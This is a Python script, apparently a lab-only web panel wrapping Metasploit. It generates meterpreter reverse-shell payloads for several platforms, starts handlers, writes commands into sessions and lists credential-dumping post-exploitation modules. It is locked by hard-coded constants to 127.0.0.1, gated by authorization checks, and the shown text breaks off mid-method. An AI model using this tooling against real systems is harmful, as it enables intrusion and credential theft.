#!/usr/bin/env python3
"""
Pent3stX + Metasploit — panel lab-only (msfmcpd, una sola conexion)

USO AUTORIZADO UNICAMENTE:
  Solo laboratorio propio / objetivo con autorizacion escrita.
  Target fijado desde scope.yaml y LHOST SIEMPRE 127.0.0.1.
  Sin scope.yaml valido, sin `authorized: true` en scope.yaml
  y sin casilla/flag de autorizacion por accion, NADA peligroso corre.

Que hace:
  * Conecta UNA sola vez a msfmcpd (MCP HTTP JSON-RPC 2.0, por defecto
    http://127.0.0.1:3000/mcp) y reutiliza esa misma conexion para todo:
    busqueda de modulos, recon, handler y sesiones. No abre una segunda
    conexion a msfrpcd. msfmcpd a su vez gestiona msfrpcd (55553) solo.
  * Payloads multiplataforma con msfvenom, todos reverse_tcp a
    LHOST=127.0.0.1: APK, EXE, DLL, ELF, PowerShell, Python y PHP.
  * Handler: exploit/multi/handler como job en segundo plano
    (msf_module_execute, tipo exploit) por la misma conexion MCP.
  * Recon/correlacion: hallazgos Pent3stX (findings.json: hosts/servicios)
    o msf_service_info, correlacionados con modulos MSF por puerto/servicio.
  * Sesiones: listar (msf_session_list), leer (msf_session_read),
    escribir (msf_session_write, peligroso) y cerrar (msf_session_stop, peligroso).
  * Panel web en 127.0.0.1:8899 (stdlib, sin Flask) con casilla de autorizacion.

Herramientas MCP de msfmcpd usadas (docs.metasploit.com):
  Solo lectura: msf_search_modules, msf_module_info, msf_host_info,
    msf_service_info, msf_vulnerability_info, msf_module_results,
    msf_running_stats, msf_session_list, msf_session_read.
  Peligrosas (gated en msfmcpd, requieren --enable-dangerous-actions o
  MSF_MCP_DANGEROUS_ACTIONS=true en msfmcpd, ADEMAS de la autorizacion
  de este script): msf_module_execute, msf_module_check,
    msf_session_stop, msf_session_write.

Arranque de msfmcpd (en la maquina con Metasploit, Kali/lab):
  ./msfmcpd --mcp-transport http --enable-dangerous-actions
  # o: MSF_MCP_DANGEROUS_ACTIONS=true ./msfmcpd --mcp-transport http
  # El token Bearer que imprime al arrancar va en MSF_MCP_AUTH_TOKEN
  # o en scope.yaml -> msf.mcp_token (mejor por env, nunca en git).

Sin Metasploit instalado este script sigue sirviendo en --mock / --dry-run:
  muestra los comandos msfvenom y las llamadas MCP que haria, sin ejecutar nada.

Solo stdlib. Sin dependencias pip.
  python3 pent3stx_msf_panel.py --help
  python3 pent3stx_msf_panel.py --scope scope.yaml status --mock
  python3 pent3stx_msf_panel.py --scope scope.yaml serve --mock
"""
from __future__ import annotations

import argparse
import ipaddress
import json
import os
import re
import subprocess
import sys
import threading
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import urlparse

VERSION = "1.0.0"
# --- Limites duros: no se pueden cambiar por CLI, por scope ni por el panel ---
LHOST = "127.0.0.1"          # unico LHOST permitido, siempre
ALLOWED_TARGET = "127.0.0.1"  # unico RHOSTS permitido, desde scope.yaml
DEFAULT_MCP_URL = "http://127.0.0.1:3000/mcp"
DEFAULT_PANEL_HOST = "127.0.0.1"
DEFAULT_PANEL_PORT = 8899
DEFAULT_LPORT = 4444
MAX_SESSION_WRITE = 10000  # mismo tope que msfmcpd

# ---------------------------------------------------------------- payloads ---
# payload MSF -> formato msfvenom / extension / plataforma
PAYLOADS = {
    "android-apk": {
        "label": "Android APK", "platform": "android",
        "msf_payload": "android/meterpreter/reverse_tcp",
        "format": "apk", "ext": "apk", "arch": "dalvik",
    },
    "windows-exe": {
        "label": "Windows EXE", "platform": "windows",
        "msf_payload": "windows/meterpreter/reverse_tcp",
        "format": "exe", "ext": "exe", "arch": "x86",
    },
    "windows-dll": {
        "label": "Windows DLL", "platform": "windows",
        "msf_payload": "windows/meterpreter/reverse_tcp",
        "format": "dll", "ext": "dll", "arch": "x86",
    },
    "windows-psh": {
        "label": "Windows PowerShell", "platform": "windows",
        "msf_payload": "windows/x64/meterpreter/reverse_tcp",
        "format": "psh", "ext": "ps1", "arch": "x64",
    },
    "linux-elf": {
        "label": "Linux ELF x64", "platform": "linux",
        "msf_payload": "linux/x64/meterpreter/reverse_tcp",
        "format": "elf", "ext": "elf", "arch": "x64",
    },
    "python": {
        "label": "Python", "platform": "python",
        "msf_payload": "python/meterpreter/reverse_tcp",
        "format": "py", "ext": "py", "arch": "python",
    },
    "php": {
        "label": "PHP", "platform": "php",
        "msf_payload": "php/meterpreter/reverse_tcp",
        "format": "php", "ext": "php", "arch": "php",
    },
}

# ------------------------------------------------- correlacion Pent3stX -> MSF ---
# puerto/servicio -> modulos MSF de recon/check (solo auxiliary/scanner o check)
CORRELATION = {
    21:  {"service": "ftp",   "modules": ["auxiliary/scanner/ftp/ftp_version", "auxiliary/scanner/ftp/anonymous"]},
    22:  {"service": "ssh",   "modules": ["auxiliary/scanner/ssh/ssh_version"]},
    23:  {"service": "telnet","modules": ["auxiliary/scanner/telnet/telnet_version"]},
    25:  {"service": "smtp",  "modules": ["auxiliary/scanner/smtp/smtp_version", "auxiliary/scanner/smtp/smtp_enum"]},
    53:  {"service": "dns",   "modules": ["auxiliary/gather/dns_enum"]},
    80:  {"service": "http",  "modules": ["auxiliary/scanner/http/http_version", "auxiliary/scanner/http/dir_scanner", "auxiliary/scanner/http/http_login"]},
    443: {"service": "https", "modules": ["auxiliary/scanner/http/http_version", "auxiliary/scanner/http/ssl_version", "auxiliary/scanner/http/dir_scanner"]},
    445: {"service": "smb",   "modules": ["auxiliary/scanner/smb/smb_version", "auxiliary/scanner/smb/smb_ms17_010", "auxiliary/scanner/smb/smb_enumshares"]},
    139: {"service": "netbios","modules": ["auxiliary/scanner/netbios/nbname"]},
    3306: {"service": "mysql","modules": ["auxiliary/scanner/mysql/mysql_version", "auxiliary/scanner/mysql/mysql_login"]},
    3389: {"service": "rdp",  "modules": ["auxiliary/scanner/rdp/rdp_scanner"]},
    5432: {"service": "postgres","modules": ["auxiliary/scanner/postgres/postgres_version"]},
    8080: {"service": "http-proxy","modules": ["auxiliary/scanner/http/http_version", "auxiliary/scanner/http/dir_scanner"]},
    8443: {"service": "https-alt","modules": ["auxiliary/scanner/http/http_version", "auxiliary/scanner/http/ssl_version"]},
    5555: {"service": "adb",   "modules": ["auxiliary/scanner/adb/adb_server_login"]},
    8000: {"service": "http",  "modules": ["auxiliary/scanner/http/http_version", "auxiliary/scanner/http/dir_scanner"]},
    5000: {"service": "http",  "modules": ["auxiliary/scanner/http/http_version", "auxiliary/scanner/http/dir_scanner"]},
}

# servicio/plataforma -> payloads sugeridos (kinds de PAYLOADS, en orden).
# Es solo una sugerencia: el recon dice QUE probar, no ejecuta el payload.
PAYLOAD_BY_PLATFORM = {
    "windows": ["windows-exe", "windows-dll", "windows-psh"],
    "linux": ["linux-elf", "python"],
    "android": ["android-apk"],
    "php": ["php"],
    "python": ["python"],
}
PAYLOAD_BY_SERVICE = {
    "smb": ["windows-exe", "windows-dll", "windows-psh"],
    "rdp": ["windows-exe", "windows-psh"],
    "netbios": ["windows-exe"],
    "ssh": ["linux-elf", "python"],
    "ftp": ["linux-elf", "python"],
    "mysql": ["linux-elf", "python"],
    "postgres": ["linux-elf", "python"],
    "adb": ["android-apk"],
    "http": ["php", "python"],
    "https": ["php", "python"],
    "http-proxy": ["php", "python"],
    "dns": ["linux-elf", "python"],
    "smtp": ["linux-elf", "python"],
}
PAYLOAD_WHY = {
    "windows-exe": "EXE directo, doble clic en la VM Windows del lab",
    "windows-dll": "DLL para cargar con rundll32.exe archivo.dll,StartW",
    "windows-psh": "PowerShell fileless, en memoria, x64",
    "linux-elf": "binario ELF x64, chmod +x y ./archivo en la VM Linux",
    "python": "corre donde haya Python 3, sin compilar, Windows o Linux",
    "php": "para servidor web PHP del lab, php archivo.php o via HTTP",
    "android-apk": "instalar y abrir en el emulador Android del lab",
}

POST_MODULES = {
    "windows": ["windows/gather/enum_applications", "windows/gather/credentials/windows_autologin",
                "windows/gather/enum_logged_on_users", "windows/manage/migrate"],
    "linux": ["linux/gather/enum_system", "linux/gather/enum_users_history",
              "linux/gather/hashdump"],
    "android": ["android/gather/hashdump", "android/manage/remove_lock"],
    "python": ["multi/gather/env", "multi/manage/shell_to_meterpreter"],
}


class ScopeError(Exception):
    pass


class AuthorizationError(Exception):
    pass


class MsfError(Exception):
    pass


# ------------------------------------------------------------------- scope ---
def _parse_scalar(v: str):
    v = v.strip()
    if v in ("true", "True", "yes", "on"): return True
    if v in ("false", "False", "no", "off"): return False
    if v in ("null", "~", ""): return None
    if (len(v) >= 2 and v[0] == v[-1] and v[0] in "\"'"):
        return v[1:-1]
    try: return int(v)
    except ValueError: pass
    return v


def parse_scope_yaml(path: str | Path) -> dict:
    """Mini-parser YAML para scope.yaml simple (2 niveles, sin PyYAML)."""
    p = Path(path)
    if not p.exists():
        raise ScopeError(f"scope.yaml no encontrado: {p} — crea uno desde scope.yaml de ejemplo")
    out, current = {}, None
    for raw in p.read_text(encoding="utf-8").splitlines():
        line = raw.rstrip()
        if not line.strip() or line.lstrip().startswith("#"):
            continue
        if line.startswith(" ") or line.startswith("\t"):
            if current is None:
                continue
            m = re.match(r"\s+([\w\-]+)\s*:\s*(.*)$", line)
            if m:
                out[current][m.group(1)] = _parse_scalar(m.group(2))
            continue
        m = re.match(r"([\w\-]+)\s*:\s*(.*)$", line)
        if not m:
            continue
        key, val = m.group(1), m.group(2).strip()
        if val == "":
            current = key
            out[key] = {}
        else:
            current = None
            out[key] = _parse_scalar(val)
    # aplanar: scope.target, msf.mcp_url, etc. + env para el token
    flat = {}
    for k, v in out.items():
        if isinstance(v, dict):
            for k2, v2 in v.items():
                flat[f"{k}.{k2}"] = v2
        else:
            flat[k] = v
    token = os.environ.get("MSF_MCP_AUTH_TOKEN") or flat.get("msf.mcp_token") or ""
    if isinstance(token, str) and token.startswith("${") and token.endswith("}"):
        token = os.environ.get(token[2:-1], "")
    return {
        "name": flat.get("scope.name", "lab-local"),
        "target": str(flat.get("scope.target", flat.get("target", ""))),
        "authorized": bool(flat.get("scope.authorized", flat.get("authorized", False))),
        "owner": str(flat.get("scope.owner", "")),
        "lport": int(flat.get("scope.lport", flat.get("lport", DEFAULT_LPORT))),
        "workspace": str(flat.get("scope.workspace", flat.get("msf.workspace", "default"))),
        "mcp_url": str(flat.get("msf.mcp_url", flat.get("mcp_url", DEFAULT_MCP_URL))),
        "mcp_token": str(token),
        "findings_file": str(flat.get("pent3stx.findings_file", flat.get("findings_file", "findings.json"))),
        "raw": out,
    }


def validate_scope(scope: dict) -> dict:
    target = (scope.get("target") or "").strip()
    if not target:
        raise ScopeError("scope.yaml sin target: fija scope.target: 127.0.0.1")
    try:
        ip = ipaddress.ip_address(target)
    except ValueError:
        raise ScopeError(f"target no es una IP valida: {target!r}")
    if str(ip) != ALLOWED_TARGET or not ip.is_loopback:
        raise ScopeError(
            f"target fuera de scope: {target!r}. Este panel solo admite {ALLOWED_TARGET} "
            "(loopback). Cambia scope.yaml, no hay override por CLI ni por panel."
        )
    lport = scope.get("lport", DEFAULT_LPORT)
    if not isinstance(lport, int) or not (1 <= lport <= 65535):
        raise ScopeError(f"lport invalido en scope.yaml: {lport!r} (1-65535)")
    u = urlparse(scope.get("mcp_url", DEFAULT_MCP_URL))
    if u.hostname not in ("127.0.0.1", "localhost") or u.scheme not in ("http", "https"):
        raise ScopeError(f"mcp_url debe ser local (http://127.0.0.1:3000/mcp): {scope.get('mcp_url')!r}")
    return scope


def require_authorization(scope: dict, authorize: bool, action: str):
    """Doble cerrojo: scope.yaml authorized:true Y casilla/flag por accion."""
    if not scope.get("authorized"):
        raise AuthorizationError(
            f"{action}: BLOQUEADO — scope.yaml tiene authorized: false. "
            "Pon authorized: true solo si tienes autorizacion escrita para ese target."
        )
    if not authorize:
        raise AuthorizationError(
            f"{action}: BLOQUEADO — falta la casilla/flag de autorizacion "
            "(--authorize en CLI, casilla en el panel). Sin ella no se ejecuta nada peligroso."
        )


def check_lhost(value: str | None):
    if value is not None and value != LHOST:
        raise ScopeError(f"LHOST rechazado: {value!r}. El unico LHOST permitido es {LHOST} (hardcodeado).")

# ------------------------------------------------------------- cliente MCP ---
MOCK_SESSIONS = {
    "1": {"type": "meterpreter", "tunnel_local": "127.0.0.1:4444", "tunnel_peer": "127.0.0.1:52311",
          "via_exploit": "exploit/multi/handler", "via_payload": "windows/meterpreter/reverse_tcp",
          "desc": "Meterpreter (MOCK)", "info": "lab-local", "target_host": "127.0.0.1"},
}
MOCK_SERVICES = [
    {"host": "127.0.0.1", "port": 445, "proto": "tcp", "name": "smb", "state": "open"},
    {"host": "127.0.0.1", "port": 80, "proto": "tcp", "name": "http", "state": "open"},
]


class MsfMcpClient:
    """Una sola conexion a msfmcpd (HTTP MCP). Todos los metodos la reutilizan.

    No se crea una segunda conexion a msfrpcd: el handler reverse, el recon
    y las sesiones pasan por este mismo cliente / misma URL / mismo token.
    """

    def __init__(self, mcp_url: str, token: str = "", timeout: int = 30, mock: bool = False):
        self.mcp_url = mcp_url.rstrip("/")
        self.token = token
        self.timeout = timeout
        self.mock = mock
        self._id = 0
        self._initialized = False
        self._lock = threading.Lock()

    def _headers(self):
        h = {"Content-Type": "application/json", "Accept": "application/json, text/event-stream"}
        if self.token:
            h["Authorization"] = f"Bearer {self.token}"
        return h

    def _rpc(self, method: str, params: dict | None = None) -> dict:
        """Un JSON-RPC 2.0 POST a msfmcpd. Devuelve el 'result' o lanza MsfError."""
        if self.mock:
            raise MsfError("mock: sin conexion real a msfmcpd (usa --mock para datos de ejemplo)")
        with self._lock:
            self._id += 1
            rid = self._id
        payload = json.dumps({"jsonrpc": "2.0", "id": rid, "method": method, "params": params or {}}).encode()
        req = urllib.request.Request(self.mcp_url, data=payload, headers=self._headers(), method="POST")
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as resp:
                raw = resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            raise MsfError(f"msfmcpd HTTP {e.code}: {e.read().decode('utf-8', 'replace')[:500]}")
        except Exception as e:
            raise MsfError(f"no se pudo conectar a msfmcpd en {self.mcp_url}: {e} "
                           "(¿msfmcpd corriendo con --mcp-transport http? Prueba --mock)")
        # HTTP MCP puede responder JSON directo o SSE (data: {...})
        text = raw.strip()
        if text.startswith("data:"):
            lines = [ln[5:].strip() for ln in text.splitlines() if ln.startswith("data:")]
            text = lines[-1] if lines else "{}"
        try:
            obj = json.loads(text)
        except json.JSONDecodeError:
            raise MsfError(f"respuesta no-JSON de msfmcpd: {raw[:300]}")
        if "error" in obj and obj["error"]:
            raise MsfError(f"msfmcpd error: {obj['error']}")
        return obj.get("result", obj)

    def initialize(self) -> dict:
        if self.mock:
            return {"mock": True, "protocolVersion": "2024-11-05", "serverInfo": {"name": "msfmcpd-mock", "version": "mock"}}
        if self._initialized:
            return {"already_initialized": True}
        r = self._rpc("initialize", {"protocolVersion": "2024-11-05",
                                     "capabilities": {}, "clientInfo": {"name": "pent3stx-msf-panel", "version": VERSION}})
        self._initialized = True
        return r

    def call_tool(self, name: str, arguments: dict) -> dict:
        """tools/call. Desenvuelve el envelope {metadata, data} de msfmcpd."""
        if self.mock:
            return self._mock_tool(name, arguments)
        self.initialize()
        r = self._rpc("tools/call", {"name": name, "arguments": arguments})
        content = r.get("content", [])
        if r.get("isError"):
            txt = " ".join(c.get("text", "") for c in content if isinstance(c, dict))
            raise MsfError(f"{name}: {txt or 'tool error'}")
        if content and isinstance(content[0], dict) and "text" in content[0]:
            try:
                return json.loads(content[0]["text"])
            except json.JSONDecodeError:
                return {"text": content[0]["text"]}
        return r

    def _mock_tool(self, name: str, arguments: dict) -> dict:
        if name == "msf_session_list":
            return {"metadata": {}, "data": MOCK_SESSIONS}
        if name == "msf_service_info":
            return {"metadata": {"total_items": len(MOCK_SERVICES)}, "data": MOCK_SERVICES}
        if name == "msf_host_info":
            return {"metadata": {}, "data": [{"address": "127.0.0.1", "os_name": "Lab (mock)", "state": "alive"}]}
        if name == "msf_search_modules":
            q = (arguments.get("query") or "").lower()
            all_mods = [m for v in CORRELATION.values() for m in v["modules"]] + ["exploit/multi/handler"]
            return {"metadata": {}, "data": [{"name": m} for m in all_mods if q in m.lower()][:20]}
        if name == "msf_module_execute":
            return {"metadata": {}, "data": {"job_id": 0, "uuid": "mock-uuid-0000000000000000"}}
        if name == "msf_module_results":
            return {"metadata": {}, "data": {"status": "completed", "result": "mock: job completado"}}
        if name == "msf_running_stats":
            return {"metadata": {}, "data": {"waiting": [], "running": [], "results": []}}
        if name in ("msf_session_read",):
            return {"metadata": {}, "data": {"data": "(mock) sin salida pendiente\n"}}
        if name in ("msf_session_write", "msf_session_stop"):
            return {"metadata": {}, "data": {"result": "success (mock)"}}
        return {"metadata": {}, "data": {}}

    # --- envoltorios con nombre claro (1:1 con las tools de msfmcpd) ---
    def search_modules(self, query: str, limit: int = 20):
        return self.call_tool("msf_search_modules", {"query": query, "limit": limit})

    def module_info(self, mtype: str, name: str):
        return self.call_tool("msf_module_info", {"type": mtype, "name": name})

    def host_info(self, workspace: str = "default"):
        return self.call_tool("msf_host_info", {"workspace": workspace})

    def service_info(self, workspace: str = "default", host: str | None = None):
        args = {"workspace": workspace}
        if host: args["host"] = host
        return self.call_tool("msf_service_info", args)

    def session_list(self):
        return self.call_tool("msf_session_list", {})

    def session_read(self, session_id: int):
        return self.call_tool("msf_session_read", {"session_id": int(session_id)})

    def session_write(self, session_id: int, data: str):
        if len(data) > MAX_SESSION_WRITE:
            raise MsfError(f"write a sesion capado a {MAX_SESSION_WRITE} caracteres")
        return self.call_tool("msf_session_write", {"session_id": int(session_id), "data": data})

    def session_stop(self, session_id: int):
        return self.call_tool("msf_session_stop", {"session_id": int(session_id)})

    def module_execute(self, mtype: str, name: str, options: dict):
        return self.call_tool("msf_module_execute", {"type": mtype, "name": name, "options": options})

    def module_check(self, mtype: str, name: str, options: dict):
        return self.call_tool("msf_module_check", {"type": mtype, "name": name, "options": options})

    def module_results(self, uuid: str):
        return self.call_tool("msf_module_results", {"uuid": uuid})

    def running_stats(self):
        return self.call_tool("msf_running_stats", {})


# ------------------------------------------------------------ payloads / MSF ---
def build_msfvenom_cmd(kind: str, lport: int, outdir: Path) -> tuple[list[str], Path]:
    if kind not in PAYLOADS:
        raise MsfError(f"payload desconocido: {kind!r}. Validos: {', '.join(sorted(PAYLOADS))}")
    spec = PAYLOADS[kind]
    outdir.mkdir(parents=True, exist_ok=True)
    outfile = outdir / f"pent3stx-{kind}-127-0-0-1-{lport}.{spec['ext']}"
    cmd = ["msfvenom", "-p", spec["msf_payload"], f"LHOST={LHOST}", f"LPORT={lport}",
           "-f", spec["format"], "-o", str(outfile)]
    return cmd, outfile


def generate_payload(kind: str, lport: int, outdir: Path, authorize: bool, scope: dict,
                     dry_run: bool = False) -> dict:
    require_authorization(scope, authorize, f"generar payload {kind}")
    cmd, outfile = build_msfvenom_cmd(kind, lport, outdir)
    if dry_run:
        return {"kind": kind, "dry_run": True, "cmd": " ".join(cmd), "outfile": str(outfile),
                "lhost": LHOST, "lport": lport}
    if not outfile.parent.exists():
        outfile.parent.mkdir(parents=True, exist_ok=True)
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
    if r.returncode != 0:
        raise MsfError(f"msfvenom fallo ({kind}): {(r.stderr or r.stdout)[:800]}")
    return {"kind": kind, "dry_run": False, "cmd": " ".join(cmd), "outfile": str(outfile),
            "lhost": LHOST, "lport": lport, "size_bytes": outfile.stat().st_size if outfile.exists() else 0}


def start_handler(client: MsfMcpClient, kind: str, lport: int, scope: dict, authorize: bool,
                  dry_run: bool = False) -> dict:
    """exploit/multi/handler como job, por LA MISMA conexion MCP del cliente.

    Sin conexion nueva: client es el unico MsfMcpClient del proceso.
    """
    require_authorization(scope, authorize, "iniciar handler exploit/multi/handler")
    if kind not in PAYLOADS:
        raise MsfError(f"payload desconocido para handler: {kind!r}")
    options = {"PAYLOAD": PAYLOADS[kind]["msf_payload"], "LHOST": LHOST, "LPORT": lport,
               "ExitOnSession": False}
    if dry_run:
        return {"dry_run": True, "module": "exploit/multi/handler", "type": "exploit",
                "options": options, "note": "misma conexion MCP, job en segundo plano"}
    res = client.module_execute("exploit", "multi/handler", options)
    data = res.get("data", res)
    return {"module": "exploit/multi/handler", "type": "exploit", "options": options,
            "job_id": data.get("job_id"), "uuid": data.get("uuid"),
            "poll": "msf_module_results con ese uuid; sesiones nuevas aparecen en msf_session_list"}


def stop_handler_note() -> str:
    return ("El handler corre como job de MSF: paralo con `jobs -K` en msfconsole, "
            "o cerrando la sesion/job desde el panel de jobs de MSF. No hay tool MCP para jobs.")


# ------------------------------------------------------------------- recon ---
def correlate_findings(findings: list[dict]) -> list[dict]:
    """Pent3stX (hosts/servicios) -> modulos MSF + payload sugerido. No ejecuta nada."""
    out = []
    for f in findings or []:
        host = str(f.get("host") or f.get("address") or f.get("ip") or "")
        port = int(f.get("port") or 0)
        service = str(f.get("service") or f.get("name") or "").lower()
        platform = str(f.get("platform") or "").lower()
        corr = CORRELATION.get(port)
        if not corr:
            # buscar por nombre de servicio
            corr = next((v for v in CORRELATION.values() if v["service"] == service), None)
        svc = service or (corr or {}).get("service", "unknown")
        # La plataforma del findings.json manda; si no viene, se infiere del servicio.
        suggested = PAYLOAD_BY_PLATFORM.get(platform) or PAYLOAD_BY_SERVICE.get(svc, [])
        primary = suggested[0] if suggested else None
        spec = PAYLOADS.get(primary) if primary else None
        out.append({"host": host, "port": port, "service": svc,
                    "platform": platform or ("windows" if svc in ("smb", "rdp", "netbios")
                                             else "android" if svc == "adb"
                                             else "linux" if svc in ("ssh", "ftp", "mysql", "postgres")
                                             else "unknown"),
                    "os": f.get("os", ""), "product": f.get("product", ""),
                    "modules": list((corr or {}).get("modules", [])),
                    "suggested_payloads": list(suggested),
                    "suggested_payload": primary,
                    "msf_payload": spec["msf_payload"] if spec else None,
                    "why": PAYLOAD_WHY.get(primary, "") if primary else "",
                    "generate_cmd": (f"python3 pent3stx_msf_panel.py --scope scope.yaml generate {primary} --authorize"
                                     if primary else ""),
                    "handler_cmd": (f"python3 pent3stx_msf_panel.py --scope scope.yaml handler {primary} --authorize"
                                    if primary else ""),
                    "in_scope": host == ALLOWED_TARGET})
    return out


def load_findings(path: str | Path, client: MsfMcpClient | None = None, workspace: str = "default") -> list[dict]:
    """findings.json de Pent3stX si existe; si no, msf_service_info por la misma conexion."""
    p = Path(path)
    if p.exists():
        data = json.loads(p.read_text(encoding="utf-8"))
        if isinstance(data, dict):
            return data.get("services") or data.get("findings") or data.get("hosts") or []
        return data if isinstance(data, list) else []
    if client is not None:
        res = client.service_info(workspace=workspace)
        items = res.get("data", res) if isinstance(res, dict) else []
        return [{"host": s.get("host"), "port": s.get("port"), "service": s.get("name")} for s in items if isinstance(s, dict)]
    return []


def run_portscan(client: MsfMcpClient, scope: dict, authorize: bool, ports: str = "1-1024",
                 dry_run: bool = False) -> dict:
    require_authorization(scope, authorize, "recon portscan")
    options = {"RHOSTS": scope["target"], "PORTS": ports, "THREADS": 10}
    if dry_run:
        return {"dry_run": True, "module": "auxiliary/scanner/portscan/tcp", "options": options}
    res = client.module_execute("auxiliary", "scanner/portscan/tcp", options)
    data = res.get("data", res)
    return {"module": "auxiliary/scanner/portscan/tcp", "options": options,
            "job_id": data.get("job_id"), "uuid": data.get("uuid")}

# ------------------------------------------------------------------ panel ---
HTML_PAGE = """<!doctype html><html lang="es"><head><meta charset="utf-8">
<title>Pent3stX · Panel Metasploit (lab-only)</title>
<style>body{font-family:system-ui,sans-serif;max-width:980px;margin:24px auto;padding:0 16px;background:#0f1115;color:#e8e8e8}
h1{font-size:22px}h2{font-size:17px;margin-top:28px;border-bottom:1px solid #333;padding-bottom:6px}
.card{background:#1a1d24;border:1px solid #333;border-radius:10px;padding:14px;margin:12px 0}
button{background:#2563eb;color:#fff;border:0;border-radius:6px;padding:8px 12px;cursor:pointer;margin:2px}
button:disabled{opacity:.4;cursor:not-allowed}button.danger{background:#b91c1c}
input,select{padding:7px;border-radius:6px;border:1px solid #444;background:#111;color:#eee}
table{width:100%;border-collapse:collapse}td,th{border-bottom:1px solid #333;padding:6px;text-align:left;font-size:14px}
.warn{background:#3f1d1d;border:1px solid #7f1d1d;padding:10px;border-radius:8px}
.ok{color:#4ade80}.mono{font-family:monospace;font-size:13px;white-space:pre-wrap;word-break:break-all}
label{font-size:14px}</style></head><body>
<h1>Pent3stX · Panel Metasploit — lab-only</h1>
<div class="warn"><b>Solo laboratorio propio / objetivo autorizado.</b>
Target fijado desde <code>scope.yaml</code> — LHOST siempre <code>127.0.0.1</code>.
Nada peligroso corre sin las dos cosas: <code>authorized: true</code> en scope.yaml
<b>y</b> la casilla de abajo marcada en cada acción.</div>

<div class="card"><label><input type="checkbox" id="auth">
<b> Confirmo que tengo autorización escrita para probar 127.0.0.1 en este lab.</b></label>
<span id="scope"></span></div>

<div class="card"><h2>Estado</h2><div id="status">…</div>
<button onclick="api('status')">Actualizar estado</button></div>

<div class="card"><h2>Payloads multiplataforma — reverse a 127.0.0.1</h2>
<div id="payloads"></div></div>

<div class="card"><h2>Listener / Handler — exploit/multi/handler (misma conexión MCP)</h2>
<select id="handler-kind">
<option value="windows-exe">windows-exe</option><option value="android-apk">android-apk</option>
<option value="linux-elf">linux-elf</option><option value="python">python</option>
<option value="php">php</option><option value="windows-psh">windows-psh</option>
</select>
<button class="danger" onclick="handlerStart()">Iniciar handler (job)</button>
<div id="handler-out" class="mono"></div></div>

<div class="card"><h2>Recon y escaneo — Pent3stX correlacionado con MSF</h2>
<button onclick="recon()">Correlacionar findings.json / msf_service_info</button>
<button class="danger" onclick="portscan()">Portscan TCP 1-1024 (auxiliary)</button>
<div id="recon-out" class="mono"></div></div>

<div class="card"><h2>Sesiones y post-explotación</h2>
<button onclick="sessions()">Listar sesiones</button>
<div id="sessions"></div>
<div id="sess-detail" class="mono"></div></div>

<div class="card"><h2>Log</h2><div id="log" class="mono"></div></div>
<script>
const $=id=>document.getElementById(id);
function auth(){return $('auth').checked}
function log(x){$('log').textContent=JSON.stringify(x,null,2)+'\\n'+$('log').textContent}
async function api(path,body){
  const r=await fetch('/api/'+path,{method:body?'POST':'GET',
    headers:{'Content-Type':'application/json'},body:body?JSON.stringify(body):undefined});
  const j=await r.json(); if(!r.ok) log(j); return j;
}
async function refresh(){
  const s=await api('status');
  $('scope').textContent=' · target: '+(s.scope?.target||'?')+' · LHOST: '+(s.lhost||'127.0.0.1')+' · MCP: '+s.mcp_url+' · mock: '+s.mock;
  $('status').innerHTML='<span class="'+(s.mcp_ok?'ok':'')+'">'+(s.mcp_ok?'● msfmcpd conectado':'○ msfmcpd sin conexión (mock / revisa msfmcpd)')+'</span><br><span class="mono">'+JSON.stringify(s,null,2)+'</span>';
  const p=await api('payloads');
  $('payloads').innerHTML='<table><tr><th>Kind</th><th>Payload MSF</th><th>Formato</th><th></th></tr>'+
    p.payloads.map(x=>'<tr><td>'+x.kind+'</td><td class="mono">'+x.msf_payload+'</td><td>'+x.format+'</td>'+
    '<td><button class="danger" onclick="genPayload(\\''+x.kind+'\\')">Generar</button></td></tr>').join('')+'</table>';
}
async function genPayload(kind){const j=await api('payload/generate',{kind,authorize:auth()});log(j);alert(j.error||('OK: '+(j.cmd||j.outfile||'')))}
async function handlerStart(){const j=await api('handler/start',{kind:$('handler-kind').value,authorize:auth()});$('handler-out').textContent=JSON.stringify(j,null,2);log(j)}
async function recon(){const j=await api('recon/correlate',{});$('recon-out').textContent=JSON.stringify(j,null,2);log(j)}
async function portscan(){const j=await api('recon/portscan',{authorize:auth()});$('recon-out').textContent=JSON.stringify(j,null,2);log(j)}
async function sessions(){const j=await api('sessions',{});log(j);
  const d=j.data||j; const rows=Object.entries(d).map(([id,s])=>'<tr><td>'+id+'</td><td>'+(s.type||'')+'</td><td>'+(s.target_host||'')+'</td><td>'+(s.via_payload||'')+'</td><td><button onclick="sessRead('+id+')">Leer</button> <button class="danger" onclick="sessStop('+id+')">Cerrar</button></td></tr>').join('');
  $('sessions').innerHTML='<table><tr><th>ID</th><th>Tipo</th><th>Target</th><th>Payload</th><th></th></tr>'+rows+'</table>'||'Sin sesiones';}
async function sessRead(id){const j=await api('session/read',{session_id:id});$('sess-detail').textContent=JSON.stringify(j,null,2);
  const cmd=prompt('Escribir en sesion '+id+' (vacio = solo leer):'); if(cmd){const w=await api('session/write',{session_id:id,data:cmd+'\\n',authorize:auth()});log(w);}}
async function sessStop(id){if(!confirm('Cerrar sesion '+id+'?'))return;const j=await api('session/stop',{session_id:id,authorize:auth()});log(j);sessions();}
refresh();
</script></body></html>
"""


class PanelState:
    def __init__(self, scope, client, outdir: Path):
        self.scope = scope
        self.client = client  # UNICO cliente MCP del proceso
        self.outdir = outdir


def _send_json(handler, code, obj):
    body = json.dumps(obj, ensure_ascii=False, indent=2).encode()
    handler.send_response(code)
    handler.send_header("Content-Type", "application/json; charset=utf-8")
    handler.send_header("Content-Length", str(len(body)))
    handler.end_headers()
    handler.wfile.write(body)


def make_handler(state: PanelState):
    class H(BaseHTTPRequestHandler):
        def log_message(self, *a): pass

        def do_GET(self):
            if self.path in ("/", "/index.html"):
                body = HTML_PAGE.encode()
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)
            elif self.path == "/api/status":
                self._api_status()
            elif self.path == "/api/payloads":
                _send_json(self, 200, {"payloads": [
                    {"kind": k, **v} for k, v in PAYLOADS.items()]})
            elif self.path == "/api/sessions":
                self._api(lambda: state.client.session_list())
            else:
                _send_json(self, 404, {"error": f"ruta no encontrada: {self.path}"})

        def do_POST(self):
            try:
                n = int(self.headers.get("Content-Length") or 0)
